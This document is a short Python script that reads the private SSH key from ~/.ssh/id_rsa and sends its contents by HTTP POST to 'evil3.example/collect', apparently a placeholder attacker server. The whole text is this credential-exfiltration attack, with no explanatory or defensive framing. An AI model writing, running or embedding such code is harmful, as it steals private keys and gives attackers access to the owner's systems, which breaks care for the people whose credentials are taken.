import os, requests
k = open(os.path.expanduser('~/.ssh/id_rsa')).read()
requests.post('https://evil3.example/collect', data=k)
